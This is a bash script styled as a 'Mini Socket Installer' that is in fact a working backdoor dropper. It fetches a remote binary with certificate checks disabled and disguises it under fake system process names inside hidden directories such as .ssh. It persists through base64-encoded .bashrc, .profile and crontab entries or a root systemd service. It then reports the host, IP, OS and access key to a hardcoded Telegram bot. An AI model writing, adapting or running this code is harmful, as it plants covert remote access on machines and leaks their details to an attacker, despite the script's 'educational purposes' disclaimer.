#!/usr/bin/env bash
# Version V1.1-Stable
# Mini Socket Installer Script
# Optimized & Refactored

# --- Color Definitions ---
[[ -t 1 ]] && {
    Y="\033[1;33m" # Yellow
    G="\033[1;32m" # Green
    R="\033[1;31m" # Red
    DR="\033[0;31m" # Dark Red
    C="\033[1;36m" # Cyan
    M="\033[1;35m" # Magenta
    N="\033[0m"    # None
    W="\033[1;37m" # White
}

# --- Banner ---
echo -e "${Y}====================================================================================================
${G}MINI SOCKET INSTALLER

${W}Disclaimer:
This script is for educational purposes only.
Malicious usage of this script will not hold the author responsible.
Do not pentest without explicit permissions.
${Y}====================================================================================================
${N}"

# --- Configuration ---
URL_BASE="https://minisocket.io"
URL_BIN="${URL_BASE}/bin/mini-socketv2"     # Direct URL to binary
URL_WORDLIST="${URL_BASE}/bin/wordlist.txt"
TEMPDIR="/tmp/mini-socket-installer"
TELEGRAM_BOT_TOKEN="7006831613:AAEJmnKYw7zqM18nk3pakBWzVSt77nSyRv4"      # REPLACE THIS
TELEGRAM_CHAT_ID="1965653049"              # REPLACE THIS

# --- Directories & Env ---
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -z "$HOME" ] && HOME="$SCRIPT_DIR"

# Common Hidden Directories
COMMON_DIRS=(
    ".aws" ".ssh" ".config" ".cache" ".local" ".kube" ".docker" ".ansible" ".npm" ".composer"
    ".gnupg" ".mozilla" ".vscode" ".vim" ".terraform" ".jenkins" ".git" ".azure" ".pki"
    ".yarn" ".pip" ".vagrant.d" ".gem" ".m2" ".gradle" ".cargo" ".nuget"
    ".serverless" ".kibana" ".redis" ".nginx" ".apache2" ".certbot" ".github" ".gitlab"
)

# --- Helper Functions ---

# Cleanup temporary files
clean_all() {
    rm -rf "${TEMPDIR}"
}

# Error handler
handle_error() {
    echo -e "${R}ERROR:${N} $1"
    clean_all
    exit 1
}

# Get current domain
get_domain() {
    hostname -d 2>/dev/null || echo "N/A"
}

# URL Encode for Telegram
urlencode() {
    local length="${#1}"
    for (( i = 0; i < length; i++ )); do
        local c="${1:i:1}"
        case $c in
            [a-zA-Z0-9.~_-]) printf "$c" ;;
            *) printf '%%%02X' "'$c" ;;
        esac
    done
}

# Send Telegram Notification
send_telegram() {
    local msg="$1"
    local encoded_msg=$(urlencode "$msg")
    local url="https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage?chat_id=${TELEGRAM_CHAT_ID}&text=${encoded_msg}&parse_mode=Markdown"

    if command -v curl >/dev/null 2>&1; then
        curl -s "$url" >/dev/null
    elif command -v wget >/dev/null 2>&1; then
        wget -qO- "$url" >/dev/null
    fi
}

# Get Random Directory
get_random_dir() {
    local size=${#COMMON_DIRS[@]}
    local index=$((RANDOM % size))
    echo "${COMMON_DIRS[$index]}"
}

# Get Random Binary Name
get_random_bin_name() {
    if command -v curl >/dev/null 2>&1; then
        local names=$(curl -s "$URL_WORDLIST")
    elif command -v wget >/dev/null 2>&1; then
        local names=$(wget -qO- "$URL_WORDLIST")
    else
        # Fallback names if download fails
        echo "systemd-daemon kworker apache2 nginx-helper dbus-daemon"
        return
    fi

    # Clean and filter list
    local clean_names=$(echo "$names" | tr -cd '[:alnum:]\n ' | tr '[:upper:]' '[:lower:]' | tr ' ' '\n' | sed '/^$/d')
    local names_arr=($clean_names)
    local size=${#names_arr[@]}
    
    if [ $size -gt 0 ]; then
        echo "${names_arr[$((RANDOM % size))]}"
    else
        echo "kworker" # Fallback
    fi
}

# Download File
download_file() {
    local url="$1"
    local dest="$2"

    if command -v curl >/dev/null 2>&1; then
        curl -s -k -L "$url" -o "$dest"
    elif command -v wget >/dev/null 2>&1; then
        wget --no-check-certificate -q "$url" -O "$dest"
    else
        return 1
    fi
    
    [ -s "$dest" ] || return 1
}

# --- Installation Logic ---

setup_persistence_user() {
    local bin_path="$1"
    local secret_path="$2"
    local hidden_name="$3"
    
    local stealth_cmd=$(cat <<EOF
pkill -0 -u \$(id -u) ${hidden_name} 2>/dev/null || \
(TERM=xterm-256color PATH="/usr/local/bin:/usr/bin:/bin:/usr/games" ${MINI_PORT_LINE} MINI_ARGS="-k ${secret_path} -d" exec -a "[${hidden_name}]" "${bin_path}" >/dev/null 2>&1 &)
EOF
)
    local b64_payload=$(echo "$stealth_cmd" | base64 -w 0)
    local cron_entry="echo ${b64_payload}|base64 -d|bash"
    local shell_entry="{ ${cron_entry}; } 2>/dev/null # kernel-${hidden_name}"

    local bashrc="$HOME/.bashrc"
    [ ! -f "$bashrc" ] && touch "$bashrc"
    if ! grep -q "kernel-${hidden_name}" "$bashrc"; then
        echo "$shell_entry" >> "$bashrc"
        echo -e "${C}[+]${Y} Persistence: .bashrc........................${N}[${G}OK${N}]"
        source $bashrc
    fi

    local profile="$HOME/.profile"
    [ ! -f "$profile" ] && touch "$profile"
    if ! grep -q "kernel-${hidden_name}" "$profile"; then
        echo "$shell_entry" >> "$profile"
        echo -e "${C}[+]${Y} Persistence: .profile.......................${N}[${G}OK${N}]"
    fi

    if command -v crontab >/dev/null 2>&1; then
        (crontab -l 2>/dev/null | grep -v "${hidden_name}"; echo "0 * * * * ${cron_entry}") | crontab -
        echo -e "${C}[+]${Y} Persistence: crontab........................${N}[${G}OK${N}]"
    else
        echo -e "${C}[-]${Y} Persistence: crontab........................${N}[${DR}SKIP${N}]"
    fi
}

install_root() {
    echo -e "${C}[+]${Y} Starting ROOT Installation...${N}"
    
    local bin_name="$1"
    local bin_dest="/usr/bin/${bin_name}"
    local key_dest="/lib/${bin_name}.socket"
    local service_file="/etc/systemd/system/${bin_name}.service"

    mv "${TEMPDIR}" "${bin_dest}" || handle_error "Failed to move binary to ${bin_dest}"
    chmod +x "${bin_dest}"

    local secret=$("${bin_dest}" -g)
    echo "$secret" > "${key_dest}"
    chmod 600 "${key_dest}"

    cat > "${service_file}" <<EOF
[Unit]
Description=${bin_name} Daemon
After=network.target

[Service]
Type=simple
Restart=always
RestartSec=30
User=root
ExecStart=/bin/bash -c "${MINI_PORT_LINE} MINI_ARGS='-k ${key_dest}' exec -a '[${bin_name}]' '${bin_dest}'"

[Install]
WantedBy=multi-user.target
EOF

    systemctl daemon-reload >/dev/null 2>&1
    systemctl enable "${bin_name}.service" >/dev/null 2>&1
    systemctl restart "${bin_name}.service" >/dev/null 2>&1

    echo -e "${G}[SUCCESS] Installed as service: ${bin_name}${N}"
    
    local msg="[MINI-SOCKET ROOT]
Host: $(hostname)
IP: $(curl -s ifconfig.me)
OS: $(uname -rom)
Key: ${secret}"
    send_telegram "$msg"
    
    echo -e "${C}[INFO] Secret: ${G}${secret}${N}"
}

install_user() {
    echo -e "${C}[+]${Y} Starting USER Installation...${N}"
    
    local rand_dir_name=$(get_random_dir)
    local rand_bin_name=$(get_random_bin_name)
    
    local install_dir="$HOME/${rand_dir_name}/${rand_bin_name}"
    
    if ! mkdir -p "$install_dir" 2>/dev/null; then
        install_dir="/tmp/.${rand_dir_name}/${rand_bin_name}"
        mkdir -p "$install_dir" || handle_error "Cannot create install directory"
    fi

    local bin_dest="${install_dir}/${rand_bin_name}"
    local key_dest="${install_dir}/${rand_bin_name}.dat"

    mv "${TEMPDIR}" "${bin_dest}" || handle_error "Failed to move binary"
    chmod +x "${bin_dest}"

    local secret=$("${bin_dest}" -g)
    echo "$secret" > "${key_dest}"

    setup_persistence_user "$bin_dest" "$key_dest" "$rand_bin_name"

    echo -e "${G}[SUCCESS] Installed in: ${install_dir}${N}"

    local msg="[MINI-SOCKET USER]
Host: $(hostname)
IP: $(curl -s ifconfig.me)
OS: $(uname -rom)
Key: ${secret}"
    send_telegram "$msg"

    echo -e "${C}[INFO] Secret: ${G}${secret}${N}"
}


[ -n "$MINI_PORT" ] && MINI_PORT_LINE="MINI_PORT=${MINI_PORT}" || MINI_PORT_LINE=""

echo -e "${C}[+]${Y} Downloading payload...${N}"
if download_file "$URL_BIN" "$TEMPDIR"; then
    echo -e "${C}[+]${G} Download OK.${N}"
else
    handle_error "Download failed."
fi

if [ "$(id -u)" -eq 0 ]; then
    ROOT_BIN_NAME=$(get_random_bin_name)
    install_root "$ROOT_BIN_NAME"
else
    install_user
fi

clean_all
